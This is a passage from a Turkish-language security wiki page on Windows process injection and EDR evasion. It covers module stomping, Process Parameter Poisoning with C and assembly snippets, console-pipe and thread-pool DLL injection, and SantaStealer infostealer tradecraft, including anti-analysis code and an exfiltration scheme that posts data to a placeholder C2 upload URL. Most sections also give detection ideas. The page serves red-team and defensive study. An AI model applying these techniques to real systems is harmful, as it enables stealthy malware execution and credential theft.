4. **Dışa Aktarım Adres Tablosunu (EAT)** ayrıştırın ve üzerine yazma işleminin başlangıç konumu olarak dışa aktarılan bir işlevin RVA değerini seçin.
5. **Etki alanını** hesaplayın: yük seçilen işlevin sınırını aşarsa bellekte onun ardından yer alan bitişik dışa aktarımların üzerine yazılır.

Sahada sıkça görülen keşif/seçim yardımcıları:

```cmd
list-process-dlls.exe -p <PID> -n -o c:\payloads\modules.txt
python find-stompable-dlls.py -d c:\Windows\System32 -i c:\payloads\modules.txt <payload_size>
python dump-exports.py -f <dll_path>
python blast-radius.py -f <dll_path> -fnc <export_name> -s <payload_size>
```

Operasyonel notlar
- `LoadLibrary`/beklenmeyen görüntü yüklemelerine ilişkin telemetriyi önlemek için uzak işlemde **zaten yüklenmiş** DLL’leri tercih edin.
- Hedef uygulama tarafından nadiren çalıştırılan dışa aktarımları tercih edin; aksi hâlde normal kod yolları, iş parçacığı oluşturulmadan önce veya sonra üzerine yazılmış baytlara erişebilir.
- Büyük implantlarda, tüm arabelleğin enjektör kaynak kodunda doğru biçimde temsil edilmesi için kabuk kodunun gömülme biçimini dize sabitinden **bayt dizisine/süslü parantezli başlatıcıya** dönüştürmek gerekir.

Tespit fikirleri
- Daha yaygın özel RWX/RX ayırmaları yerine **görüntü destekli yürütülebilir sayfalara** yapılan uzak bellek yazmaları (`MEM_IMAGE`, `PAGE_EXECUTE*`).
- Bellekteki baytları diskteki destek dosyasıyla artık eşleşmeyen dışa aktarım giriş noktaları.
- İlk baytları kısa süre önce değiştirilmiş meşru bir DLL dışa aktarımının içinde yürütmeye başlayan uzak iş parçacıkları veya bağlam yönlendirmeleri.
- DLL `.text` sayfalarına yönelik şüpheli `VirtualProtect(Ex)` / `WriteProcessMemory` çağrı dizileri ve ardından iş parçacığı oluşturulması.

## <span class="translation-source-anchor" id="process-parameter-poisoning-p3"></span>İşlem Parametrelerini Zehirleme (P3)

İşlem Parametrelerini Zehirleme (P3), klasik uzak yazma yolunu (`VirtualAllocEx` + `WriteProcessMemory`) kullanmayan bir **işlem enjeksiyonu / EDR atlatma** tekniğidir. Baytları hâlihazırda çalışan bir hedefe kopyalamak yerine, Windows’un **seçili `CreateProcessW` başlangıç parametrelerini alt işleme kopyalaması** ve bunları `PEB->ProcessParameters` içine kaydetmesi özelliğinden yararlanır. (`RTL_USER_PROCESS_PARAMETERS`).<sup>[[28]](#references)[[29]](#references)</sup>

### <span class="translation-source-anchor" id="createprocessw-tarafından-kopyalanan-poisonable-carrierlar"></span><span class="translation-source-anchor" id="poisonable-carriers-copied-by-createprocessw"></span>`CreateProcessW` tarafından kopyalanan zehirlenebilir taşıyıcılar

Kullanışlı taşıyıcılar:

- `lpCommandLine` → `RTL_USER_PROCESS_PARAMETERS.CommandLine`
- `lpEnvironment` (`CREATE_UNICODE_ENVIRONMENT` ile) → `RTL_USER_PROCESS_PARAMETERS.Environment`
- `STARTUPINFO.lpReserved` → `RTL_USER_PROCESS_PARAMETERS.ShellInfo`

Taşıyıcılarla ilgili pratik kısıtlamalar:

- `CreateProcessW` için `lpCommandLine`, **yazılabilir belleği** işaret etmelidir; ayrıca sonlandırıcı null karakter dâhil en fazla **32.767 Unicode karakter** olabilir.
- `lpEnvironment`, art arda gelen `NAME=VALUE\0` dizelerinden oluşan ve fazladan bir `\0` ile sonlandırılan bir Unicode ortam bloğu olmalıdır.
- `lpReserved` resmî olarak ayrılmıştır; bu nedenle `ShellInfo` eşlemesi, belgelenmiş ve kararlı bir sözleşme yerine uygulama ayrıntısı olarak değerlendirilmelidir.

Bu, normal süreç oluşturmayı **yük aktarımı ilkel işlemi** hâline getirir. Operatör, saldırganın denetimindeki başlangıç verileriyle alt süreci oluşturur ve süreçler arası kopyalamayı Windows’a yaptırır.

### <span class="translation-source-anchor" id="remote-write-apileri-olmadan-remote-lookup-akışı"></span><span class="translation-source-anchor" id="remote-lookup-flow-without-remote-write-apis"></span>Uzak yazma API’leri olmadan uzaktan arama akışı

Alt süreç oluşturulduktan sonra, kopyalanan arabelleği **salt okunur** ilkellerle bulun:

1. `NtQueryInformationProcess(ProcessBasicInformation)` → `PROCESS_BASIC_INFORMATION.PebBaseAddress` değerini alın
2. Uzak `PEB`’yi okuyun
3. `PEB.ProcessParameters` işaretçisini izleyin
4. `RTL_USER_PROCESS_PARAMETERS` yapısını okuyun
5. Seçilen işaretçiyi kullanın:
   - `parameters.CommandLine.Buffer`
   - `parameters.Environment`
   - `parameters.ShellInfo.Buffer`

En yalın akış:

```c
NtQueryInformationProcess(hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), &retLen);
NtReadVirtualMemoryEx(hProcess, pbi.PebBaseAddress, &peb, sizeof(peb), &bytesRead, 0);
NtReadVirtualMemoryEx(hProcess, peb.ProcessParameters, &params, sizeof(params), &bytesRead, 0);
// params.CommandLine.Buffer / params.Environment / params.ShellInfo.Buffer
```

### <span class="translation-source-anchor" id="executing-the-copied-parameter-buffer"></span>Kopyalanan parametre arabelleğini yürütme

Kopyalanan parametre bölgesi genellikle yürütülebilir değil, `RW` durumundadır. Yaygın bir P3 zinciri şöyledir:

1. Süreci normal şekilde oluşturun (askıya alınmış olarak değil)
2. Seçilen parametre sayfasını `NtProtectVirtualMemory` / `VirtualProtectEx` ile yürütülebilir hâle getirin
3. `PROCESS_INFORMATION` içinde zaten döndürülen ana iş parçacığı tanıtıcısını yeniden kullanın
4. `NtSetContextThread` ile yürütmeyi yönlendirin (`CONTEXT_CONTROL`, `RIP`’yi üzerine yazın)

Klasik iş parçacığı ele geçirme iş akışlarından farklı olarak bu yöntem **gerektirmez** `SuspendThread` / `ResumeThread`; döndürülen ana iş parçacığı tanıtıcısının bağlamı doğrudan değiştirilebilir.

Bu, ekleme işlemleri için yaygın olarak izlenen çeşitli API’lerden kaçınmayı sağlar:

- `VirtualAllocEx` / `NtAllocateVirtualMemory(Ex)`
- `WriteProcessMemory` / `NtWriteVirtualMemory`
- `CreateRemoteThread` / `NtCreateThreadEx`
- çoğunlukla `SuspendThread` / `ResumeThread` de kullanılır

### <span class="translation-source-anchor" id="null-bayt-sınırlaması-ve-aşamalı-shellcode"></span><span class="translation-source-anchor" id="null-byte-limitation-and-staged-shellcode"></span>Null bayt sınırlaması ve aşamalı kabuk kodu

Üç taşıyıcının tamamı **dize veya dize benzeri veriler** olduğundan, `0x00` içeren ham bir yük aktarım sırasında kesilir. Uygulanabilir bir çözüm, sabitleri çalışma zamanında yeniden oluşturan ve ardından istenen ikinci aşamayı yükleyen **null içermeyen bir ilk aşama** kullanmaktır.

Basit bir yöntem, XOR tabanlı sabit sentezidir:

```asm
mov rax, XOR_A
mov r15, XOR_B
xor rax, r15 ; result = desired value, without embedding 0x00 bytes
```

Bu yöntem, ilk aşamanın aktarılan parametreye null bayt yerleştirmeden yığın dizeleri, API bağımsız değişkenleri, DLL yolları veya ikinci aşama kabuk kodu yükleyicisi oluşturmasını sağlar.

### <span class="translation-source-anchor" id="ilk-aşamadan-stack-tabanlı-api-çağrıları"></span><span class="translation-source-anchor" id="stack-based-api-calls-from-the-first-stage"></span>İlk aşamadan yığın tabanlı API çağrıları

İlk aşamanın `LoadLibraryA` gibi API'leri çağırması gerekiyorsa şunları yapabilir:

- dizeyi/arabelleği hedef yığının üzerine itmek
- **32 baytlık x64 gölge alanını** ayırmak
- `RCX`, `RDX`, `R8`, `R9` kayıtlarını sabit değerlere veya `RSP`'ye göreli işaretçilere ayarlamak
- çağrıdan önce `RSP`'yi **16 bayt hizalı** tutmak

Ardından ikinci aşama yığından `PAGE_READWRITE` tahsisine kopyalanabilir, `VirtualProtect` ile `PAGE_EXECUTE_READ` olarak değiştirilebilir ve doğrudan RWX tahsisinden kaçınarak bu konuma atlanabilir.

### <span class="translation-source-anchor" id="detection-ideas"></span>Tespit fikirleri

Yazarların belirttiği iyi avlanma fırsatları:

- `VirtualProtectEx` / `NtProtectVirtualMemory` ile **süreç parametre sayfalarının yürütülebilir hâle getirilmesi**
- bu koruma değişikliğinin ardından `SetThreadContext` / `NtSetContextThread` kullanılması
- `PEB`'nin, ardından `RTL_USER_PROCESS_PARAMETERS`'ın uzaktan okunması
- süreç oluşturulurken olağan dışı uzunlukta / yüksek entropili `lpCommandLine`, `lpEnvironment` veya `STARTUPINFO.lpReserved` değerleri

### <span class="translation-source-anchor" id="notes"></span>Notlar

- P3, başlı başına tam bir yürütme yöntemi değil, **süreçler arası aktarım hilesidir**: kopyalanan parametrenin yine de yürütme izni değişikliğine ve yürütmeyi başka yöne yönlendirme yöntemine ihtiyacı vardır.
- Yazarlar `RtlCreateProcessReflection` / Dirty Vanity'yi değerlendirmiş ancak `NtWriteVirtualMemory` ve `NtCreateThreadEx` gibi şüpheli ilkel işlemlere dahilen ulaştığı için reddetmiştir.

İş parçacığı açıklamaları üzerinden **mevcut** bir Windows sürecine yük taşınması ve ardından bekleyen iş parçacığının dönüş adresinin ele geçirilmesi için bkz. [İş Parçacığı Adlandırma ve Bekleyen İş Parçacığını Ele Geçirme](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md).

## <span class="translation-source-anchor" id="console-stdin-pipe-injection"></span>Konsol STDIN kanalı enjeksiyonu

Etkileşimli bir konsol alt süreci, **yük aktarımı yöntemi** olarak da kullanılabilir. Enjektör, alt sürecin standart girişini bir kanala yönlendirir ve bir işaretleyicinin ardından kabuk kodunu gönderir. Konsol programı verileri kendi özel belleğine okuduktan sonra enjektör bu arabelleği bulur, yürütülebilir hâle getirir ve bir alt süreç iş parçacığını buraya yönlendirir. Bu yöntem `VirtualAllocEx` ve `WriteProcessMemory` kullanımını önler; ancak genel amaçlı bir EDR atlatma yöntemi değil, yine de süreç enjeksiyonudur.<sup>[[41]](#references)</sup>

"Adlandırılmış kanal" olarak tanımlanmasına rağmen referans uygulama, bir **anonim kanal** oluşturan `CreatePipe` işlevini çağırır. Windows, anonim kanalları dahili olarak benzersiz adlara sahip kanal nesneleriyle uygular; ancak PoC ne bir `\\.\pipe\<name>` yol seçer ne de `CreateNamedPipe` çağrısı yapar. Varsayılan güvenlik tanımlayıcısıyla devralınabilir tanıtıcılar oluşturur, okuma tanıtıcısını `STARTUPINFO.hStdInput` içine yerleştirir, `STARTF_USESTDHANDLES` ayarını yapar ve tanıtıcı devralma etkin olarak yeni bir alt süreç başlatır. Bu nedenle bu PoC, sağlanan konsol yürütülebilir dosyasını başlatır; boru hattını mevcut bir sürece bağlamaz.<sup>[[41]](#references)[[42]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="referans-iş-akışı"></span><span class="translation-source-anchor" id="reference-workflow"></span>Örnek iş akışı

Uygulama şu adımları izler:<sup>[[41]](#references)</sup>

1. Alt sürecin `STDIN` ve `STDOUT` akışları için anonim boru çiftleri oluşturun. Üst sürece ait iki tanıtıcıda kalıtımı kapatın ve işlem oluşturulduktan sonra alt sürece ait kopyaları üst süreçte kapatın.
2. `netsh.exe` veya `nslookup.exe` gibi etkileşimli bir yürütülebilir dosyayı `CREATE_NEW_CONSOLE` ile başlatın. Alt süreç, yönlendirilmiş standart tanıtıcıları devralır.
3. `WriteFile` ile üst sürece ait `STDIN` tanıtıcısı üzerinden `rawData` ikili dizisinin tamamını gönderin. Konsol programı baytları tüketir ve bunların bir kopyasını özel, ayrılmış bölgelerinden birinde bırakır.
4. Alt sürecin adres alanını `VirtualQueryEx` ile tarayın, aday `MEM_PRIVATE` bölgelerini `ReadProcessMemory` ile okuyun ve `rawData` dizisinin başındaki işaretçiyi arayın.
5. Bulunan arabelleğin korumasını `VirtualProtectEx` ile `PAGE_EXECUTE_READWRITE` olarak değiştirin.
6. Ana iş parçacığını belirleyip askıya alın, `NtSetContextThread` ile `RIP` değerini `found_address + 0x19` olarak ayarlayın ve iş parçacığını devam ettirin.

```powershell
InjectSetConsole.exe C:\Windows\System32\netsh.exe
```

Sağlanan uygulama x64'e özeldir: `CONTEXT.Rip` değerini değiştirir ve gömülü yükü x64 kabuk kodudur. `rawData`, 25 baytlık bir işaretçiyle başlar; dolayısıyla yürütülebilir baytlar onaltılık `0x19` konumundan başlar. Yükü değiştirirken bu düzeni koruyun veya işaretçiyi, arama vektörünü, dizi boyutunu ve yürütme konumunu birlikte güncelleyin. Kaynak kodundaki yorumlarda `0x0A`, `0x0D` ve `0x1A` karakterleri de sorunlu karakterler olarak listeleniyor. Bu iş akışı, alt sürecin belirtecini veya ayrıcalıklarını değiştirmez.<sup>[[41]](#references)</sup>

Küçük yerel yardımcı programlar ve yük derleme örüntüleri için [Windows C Payloads](windows-local-privilege-escalation/windows-c-payloads.md) sayfasına bakın.

## <span class="translation-source-anchor" id="shellcode-kullanmadan-thread-pool-callback-dll-injection-dllparty"></span><span class="translation-source-anchor" id="thread-pool-callback-dll-injection-without-shellcode-dllparty"></span>Kabuk kodu kullanmadan iş parçacığı havuzu geri çağırım DLL enjeksiyonu (DLLParty)

DLLParty, enjekte edilmiş bir geri çağırım saplamasını yürütmek yerine mevcut bir hedef çalışan iş parçacığının `LoadLibraryA` çağırmasını sağlayacak şekilde PoolParty tarzı iş parçacığı havuzu enjeksiyonunu uyarlar. Dağıtım ilkeli, hedef havuzun G/Ç tamamlama bağlantı noktasına kuyruğa alınan bir `TP_DIRECT` tamamlamasıdır. Bu yöntem süreç izinlerini aşmaz: PoC, `OpenProcess(PROCESS_ALL_ACCESS)` çağrısını yapar ve hedef belleğin okunabilir/yazılabilir olmasını, ayrıca çalışan fabrikası ve tamamlama bağlantı noktası tanıtıcılarının çoğaltılabilir olmasını gerektirir.<sup>[[46]](#references)[[47]](#references)</sup>

Windows x64'te çalışan, yığındaki `TP_CALLBACK_INSTANCE` nesnesine bir işaretçiyi ilk geri çağırım bağımsız değişkeni olan `RCX` içinde iletir. `LoadLibraryA` aynı işaretçiyi bir `LPCSTR` olarak yorumlar. Test edilen yolda `TppWorkerThread`, işaretçiyi `RSP+0x178` konumunda oluştururken bu nesneye yaptığı ilk olağan yazma işlemini `RSP+0x1d0` konumunda gerçekleştirir. Bu nedenle, 0x58 baytlık bu öneke sığan, null ile sonlandırılmış bir DLL yolu, dağıtım öncesinde üzerine yazılmadan örneğin başlangıcında yer alabilir. Bu, belirli bir derlemeye ilişkin bir gözlemdir; belgelenmiş bir Windows ABI garantisi değildir.<sup>[[46]](#references)[[47]](#references)</sup>

Örnek iş akışı şöyledir:<sup>[[46]](#references)[[47]](#references)</sup>

1. Hedefin tanıtıcılarını `NtQuerySystemInformation(SystemHandleInformation)` ile numaralandırın ve nesne türlerini sorgulayarak `TpWorkerFactory` tanıtıcılarını belirleyin. Bir çalışan fabrikası tanıtıcısını çoğaltıp `WorkerFactoryBasicInformation` bilgilerini sorgulayın; `StartParameter`, uzak `TP_POOL` nesnesini verir. `TotalWorkerCount == 0` olan fabrikaları atlayın.
2. Oku `TP_POOL.CompletionPort` ve havuzun özel çalışan listesini dolaş. Test edilen Windows 10 19045 x64 derlemesinde (`ntdll.dll 10.0.19041.4842`), listenin başı `pool+0x60` konumundadır; her bağlantı `worker+0x10` konumundadır, bu nedenle geri çağırma örneği yuvası `worker+0x38`, `link+0x28` değerine eşittir. PoC; işaretçi hizalamasını, bağlantıların karşılıklılığını, havuz sahipliğini, sıfır olmayan iş parçacığı kimliklerini, yinelenen düğümleri ve kararlı bir liste başlığını denetler.
3. Sıraya alınmış tamamlama herhangi bir çalışan tarafından tüketilebileceğinden, DLL yolunu kurtarılan **her** çalışan yuvasına yaz. Yazılabilir hedef belleğine `TP_DIRECT` yapısını yerleştir ve `Callback = LoadLibraryA` olarak ayarla. PoC, `VirtualAllocEx` yerine çalışan yığınında `last_slot-0x500` konumunu kullanır; bu uzaklık deneysel niteliktedir ve etkin yığın verileriyle çakışmamalıdır.
4. Hedefin tamamlama bağlantı noktası tanıtıcısını çoğalt ve `ZwSetIoCompletion(port, remote_direct, 0, 0, 0)` çağrısını yap. Uzak `TP_DIRECT` adresi tamamlama anahtarıdır. Mevcut bir çalışan, üzerine yazılmış geri çağırma örneği işaretçisiyle `LoadLibraryA` çağrısını yaparak hedefin zaten erişebildiği bir DLL'yi yükler.

PoC bir hedef PID (`DLLParty.exe <target_pid>`) alır ve `DLLParty.cpp` içinde sabit kodlanmış bir DLL yolu kullanır; x64 yürütülebilir dosyasını derlemeden önce hedefin erişebileceği bir yol belirle. Ayrıca uzak geri çağırma olarak kendi işleminin `LoadLibraryA` adresini kullanır; bu nedenle bu adresin hedefte de geçerli olduğunu varsayar. Kod, yol uzunluğunu 0x58 baytlık öneke göre denetlemez ve çalışan dolaşımının son öğeyi indislemeden önce bir yuva bulup bulmadığını kontrol etmez. Hedef derleme için özel ofsetleri, yığın düzenini ve yazılabilir alanı yeniden doğrula. `CreateRemoteThreadEx`, kabuk kodu ve `VirtualAllocEx` kullanılmaması, işlemler arası yazma işlemlerini veya DLL yükleme telemetrisini ortadan kaldırmaz.<sup>[[46]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="fileless-evasion-ve-credential-theft-için-santastealer-tradecraftı"></span><span class="translation-source-anchor" id="santastealer-tradecraft-for-fileless-evasion-and-credential-theft"></span>Dosyasız Kaçınma ve Kimlik Bilgisi Hırsızlığı için SantaStealer Taktikleri

SantaStealer (BluelineStealer olarak da bilinir), modern bilgi hırsızlarının AV atlatmayı, analiz karşıtı yöntemleri ve kimlik bilgilerine erişimi tek bir iş akışında nasıl birleştirdiğini gösterir.<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="keyboard-layout-gating-ve-sandbox-delay"></span><span class="translation-source-anchor" id="keyboard-layout-gating--sandbox-delay"></span>Klavye düzenine göre filtreleme ve sanal alanda gecikme

- Bir yapılandırma bayrağı (`anti_cis`), yüklü klavye düzenlerini `GetKeyboardLayoutList` aracılığıyla listeler. Kiril alfabesi kullanan bir düzen bulunursa örnek, boş bir `CIS` işaretçisi bırakır ve hırsızlık modüllerini çalıştırmadan önce sonlanır; böylece hariç tutulan bölgelerde hiçbir zaman etkinleşmezken tehdit avcılığı için bir iz bırakır.

```c
HKL layouts[64];
int count = GetKeyboardLayoutList(64, layouts);
for (int i = 0; i < count; i++) {
    LANGID lang = PRIMARYLANGID(HIWORD((ULONG_PTR)layouts[i]));
    if (lang == LANG_RUSSIAN) {
        CreateFileA("CIS", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
        ExitProcess(0);
    }
}
Sleep(exec_delay_seconds * 1000); // config-controlled delay to outlive sandboxes
```

### <span class="translation-source-anchor" id="layered-check_antivm-logic"></span>Katmanlı `check_antivm` mantığı

- A varyantı işlem listesini dolaşır, her adı özel bir döngüsel sağlama toplamıyla özetler ve sonucu hata ayıklayıcılar/sanal alanlar için gömülü engelleme listeleriyle karşılaştırır; bilgisayar adı üzerinde de sağlama toplamını yineler ve `C:\analysis` gibi çalışma dizinlerini denetler.
- B varyantı sistem özelliklerini (asgari işlem sayısı, yakın zamandaki çalışma süresi) inceler, VirtualBox eklentilerini saptamak için `OpenServiceA("VBoxGuest")` çağrısını yapar ve tek adımlı yürütmeyi fark etmek amacıyla uyku aralıklarının çevresinde zamanlama denetimleri gerçekleştirir. Herhangi bir eşleşme, modüller başlatılmadan önce işlemi durdurur.

### <span class="translation-source-anchor" id="fileless-yardımcı--çift-chacha20-reflective-loading"></span><span class="translation-source-anchor" id="fileless-helper--double-chacha20-reflective-loading"></span>Dosyasız yardımcı modül + çift ChaCha20 yansıtmalı yükleme

- Birincil DLL/EXE, diske bırakılan veya belleğe elle eşlenen bir Chromium kimlik bilgisi yardımcı modülü içerir; dosyasız mod, içe aktarımları/yeniden konumlandırmaları kendi başına çözümler, bu nedenle yardımcı modüle ait hiçbir dosya izi yazılmaz.
- Bu yardımcı modül, ikinci aşama DLL'sini ChaCha20 ile iki kez şifrelenmiş olarak saklar (iki adet 32 baytlık anahtar + 12 baytlık nonce). Her iki şifre çözme geçişinin ardından, ikili veriyi yansıtmalı olarak yükler (`LoadLibrary` olmadan) ve [ChromElevator](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption)'dan türetilmiş `ChromeElevator_Initialize/ProcessAllBrowsers/Cleanup` dışa aktarma işlevlerini çağırır.<sup>[[25]](#references)</sup>
- ChromElevator yordamları, canlı bir Chromium tarayıcısına kod enjekte etmek için doğrudan sistem çağrılarıyla yansıtmalı işlem boşaltma yöntemini kullanır, AppBound Encryption anahtarlarını devralır ve ABE güçlendirmesine rağmen SQLite veritabanlarından parolaları/çerezleri/kredi kartı bilgilerini doğrudan çözer.


### <span class="translation-source-anchor" id="modüler-bellek-içi-toplama-ve-parçalı-http-exfil"></span><span class="translation-source-anchor" id="modular-in-memory-collection--chunked-http-exfil"></span>Modüler bellek içi koleksiyon ve parçalı HTTP ile dışarı sızdırma

- `create_memory_based_log`, genel `memory_generators` işlev işaretçisi tablosunda dolaşır ve etkinleştirilmiş her modül için (Telegram, Discord, Steam, ekran görüntüleri, belgeler, tarayıcı uzantıları vb.) bir iş parçacığı başlatır. Her iş parçacığı sonuçları paylaşılan arabellek yazıp yaklaşık 45 saniyelik birleştirme süresinin ardından dosya sayısını bildirir.
- İşlem tamamlanınca her şey statik olarak bağlanmış `miniz` kitaplığıyla `%TEMP%\\Log.zip` olarak sıkıştırılır. Ardından `ThreadPayload1`, 15 saniye bekler ve arşivi 10 MB'lık parçalar hâlinde HTTP POST ile `http://<C2>:6767/upload` adresine gönderir; tarayıcıya ait bir `multipart/form-data` sınırını (`----WebKitFormBoundary***`) taklit eder. Her parçaya `User-Agent: upload`, `auth: <build_id>`, isteğe bağlı `w: <campaign_tag>` eklenir; son parçaya ise C2'nin yeniden birleştirmenin tamamlandığını anlaması için `complete: true` eklenir.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Gelişmiş Kaçınma Teknikleri: Hassas Modül Stomping](https://medium.com/@toneillcodes/advanced-evasion-tradecraft-precision-module-stomping-b51feb0978fe)
- [2] [toneillcodes/windows-process-injection](https://github.com/toneillcodes/windows-process-injection)
- [3] [Kristal Kiti – blog](https://rastamouse.me/crystal-kit/)
- [4] [Kristal Kiti – GitHub](https://github.com/rasta-mouse/Crystal-Kit)
- [5] [Elastic – Çağrı yığınları: kötü amaçlı yazılımlara artık bedava geçiş yok](https://www.elastic.co/security-labs/call-stacks-no-more-free-passes-for-malware)
- [6] [Crystal Palace – belgeler](https://tradecraftgarden.org/docs.html)
- [7] [simplehook – örnek](https://tradecraftgarden.org/simplehook.html)
- [8] [stackcutting – örnek](https://tradecraftgarden.org/stackcutting.html)
- [9] [Draugr – çağrı yığını sahteciliği PIC](https://github.com/NtDallas/Draugr)
- [10] [Unit42 – DarkCloud Stealer için yeni bulaşma zinciri ve ConfuserEx tabanlı gizleme](https://unit42.paloaltonetworks.com/new-darkcloud-stealer-infection-chain/)
- [11] [Synacktiv – Sıfır güveninize güvenmeli misiniz? Zscaler duruş denetimlerini aşma](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [12] [Check Point Research – ToolShell'den Önce: Storm-2603'ün Önceki Fidye Yazılımı Operasyonlarını İnceleme](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [13] [Hexacorn – DLL ForwardSideLoading: Yönlendirilen Dışa Aktarımların Kötüye Kullanılması](https://www.hexacorn.com/blog/2025/08/19/dll-forwardsideloading/)
- [14] [Windows 11 Yönlendirilen Dışa Aktarımlar Envanteri (apis_fwd.txt)](https://hexacorn.com/d/apis_fwd.txt)
- [15] [Microsoft Learn – Dinamik bağlantı kitaplığı arama sırası](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [16] [Microsoft Learn – İşlem güvenliği ve erişim hakları](https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights)
- [17] [Microsoft – EKU başvurusu (MS-PPSEC)](https://learn.microsoft.com/openspecs/windows_protocols/ms-ppsec/651a90f3-e1f5-4087-8503-40d804429a88)
- [18] [Sysinternals – İşlem İzleyicisi](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [19] [CreateProcessAsPPL başlatıcısı](https://github.com/2x7EQ13/CreateProcessAsPPL)
- [20] [Zero Salarium – EDR’lerle Korunan Süreç Işığının (PPL) Desteğiyle Mücadele](https://www.zerosalarium.com/2025/08/countering-edrs-with-backing-of-ppl-protection.html)
- [21] [Zero Salarium – Klasör Yönlendirme Tekniğiyle Windows Defender’ın Koruyucu Kabuğunu Kırmak](https://www.zerosalarium.com/2025/09/Break-Protective-Shell-Windows-Defender-Folder-Redirect-Technique-Symlink.html)
- [22] [Microsoft – mklink komut başvurusu](https://learn.microsoft.com/windows-server/administration/windows-commands/mklink)
- [23] [Check Point Research – Saf Perdenin Ardında: RAT’ten Oluşturucuya, Oradan Kodlayıcıya](https://research.checkpoint.com/2025/under-the-pure-curtain-from-rat-to-builder-to-coder/)
- [24] [Rapid7 – SantaStealer Şehre Geliyor: Yeni ve İddialı Bir Bilgi Hırsızı](https://www.rapid7.com/blog/post/tr-santastealer-is-coming-to-town-a-new-ambitious-infostealer-advertised-on-underground-forums)
- [25] [ChromElevator – Chrome App Bound Şifrelemesinin Çözülmesi](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption)
- [26] [Check Point Research – GachiLoader: API İzlemeyle Node.js Kötü Amaçlı Yazılımlarını Etkisizleştirmek](https://research.checkpoint.com/2025/gachiloader-node-js-malware-with-api-tracing/)
- [27] [Uyuyan Güzel: Crystal Palace ile Adaptix’i Uyutmak](https://maorsabag.github.io/posts/adaptix-stealthpalace/sleeping-beauty/)
- [28] [SensePost – Süreç Parametresi Zehirleme](https://sensepost.com/blog/2026/process-parameter-poisoning/)
- [29] [Orange Siber Savunma – p3-loader](https://github.com/Orange-Cyberdefense/p3-loader)
- [30] [Uyuyan Güzel II: CFG, CET ve Yığın Sahteciliği](https://maorsabag.github.io/posts/adaptix-stealthpalace/sleeping-beauty-ii)
- [31] [Ekko uyku gizleme tekniği](https://github.com/Cracked5pider/Ekko)
- [32] [SysWhispers4 – GitHub](https://github.com/JoasASantos/SysWhispers4)
- [33] [blog.xpnsec.com - Dotnet ETW’nizi Gizleme](https://blog.xpnsec.com/hiding-your-dotnet-etw)
- [34] [repnz/etw-providers-docs](https://github.com/repnz/etw-providers-docs)
- [35] [trustedsec.com - Kırmızı Takım Operasyonlarında Chrome Remote Desktop’ı Kötüye Kullanma: Uygulamalı Bir Kılavuz](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide)
- [36] [Check Point Research - BTR Reforged: Defender’ın Düzeltme Sürücüsünü Çekirdek İşlem İlkel Öğesi Olarak Silahlandırma](https://research.checkpoint.com/2026/btr-reforged-weaponizing-defenders-remediation-driver-as-a-kernel-operation-primitive/)
- [37] [Döküm-GUY - BTR_CLI](https://github.com/Dump-GUY/BTR_CLI)
- [38] [MDSec Function Peekaboo yardımcı kodu](https://github.com/mdsecactivebreach/functionpeekaboo)
- [39] [MDSec - Function Peekaboo: LLVM Kullanarak Kendini Maskeleyen İşlevler Oluşturma](https://mdsec.co.uk/2025/10/function-peekaboo-crafting-self-masking-functions-using-llvm/)
- [40] [Microsoft Öğrenimi - VirtualProtect](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect)
- [41] [TwoSevenOneT - InjectSetConsole kaynak kodu](https://github.com/TwoSevenOneT/InjectSetConsole)
- [42] [Microsoft Learn - CreatePipe işlevi](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-createpipe)
- [43] [Microsoft Learn - Yönlendirilmiş Girdi ve Çıktıyla Alt Süreç Oluşturma](https://learn.microsoft.com/en-us/windows/win32/procthread/creating-a-child-process-with-redirected-input-and-output)
- [44] [Praetorian - GhostPack Necromancy: C# araçlarını WasmForge ile yeniden oluşturma](https://praetorian.com/blog/wasmforge-csharp-ghostpack-edr-evasion)
- [45] [WasmForge - C# / .NET projelerini derleme](https://github.com/praetorian-inc/wasmforge/blob/main/docs/CSHARP.md)
- [46] [DLLParty kavram kanıtı ve kaynak kodu](https://github.com/epersic/DLLParty)
- [47] [DLLParty — kabuk kodu gerektirmeyen DLL enjeksiyonu için iş parçacığı havuzu dahili bileşenlerinin kötüye kullanılması](https://medium.com/@persic.eno/dllparty-abusing-thread-pool-internals-for-shellcodeless-dll-injection-7c84106f7745)
- [48] [EMBER2024 kıyaslama veri kümesi ve thrember araçları](https://github.com/FutureComputing4AI/EMBER2024)
- [49] [Kırmızı takım implantlarını değerlendirmek için EMBER2024'ü kullanma](https://mez0.cc/posts/evaluating-implants-with-ember/)
- [50] [MSec Operations – Makine öğrenimi tabanlı tespitlerden kaçınma](https://msecops.de/blog/posts/ml-evasion/)
- [51] [Kaspersky Securelist – NetamLoader XAML tabanlı .NET yükleme çerçevesi](https://securelist.com/netamloader/121676)
- [52] [Microsoft Learn – AMSI_RESULT numaralandırması](https://learn.microsoft.com/en-us/windows/win32/api/amsi/ne-amsi-amsi_result)
- [53] [Microsoft Learn – IAntimalware::Scan yöntemi](https://learn.microsoft.com/en-us/windows/win32/api/amsi/nf-amsi-iantimalware-scan)
- [54] [Zscaler ThreatLabz - 2CLoader teknik analizi](https://zscaler.com/blogs/security-research/2cloader-new-malware-loader-delivering-vidar-and-remus)
- [55] [tprtdll enjeksiyonuna genel bakış ve dışa aktarma envanteri](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/README.md)
- [56] [Trusted-twin kendi kendine enjeksiyon PoC'si](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/trustedtwin_self.cpp)
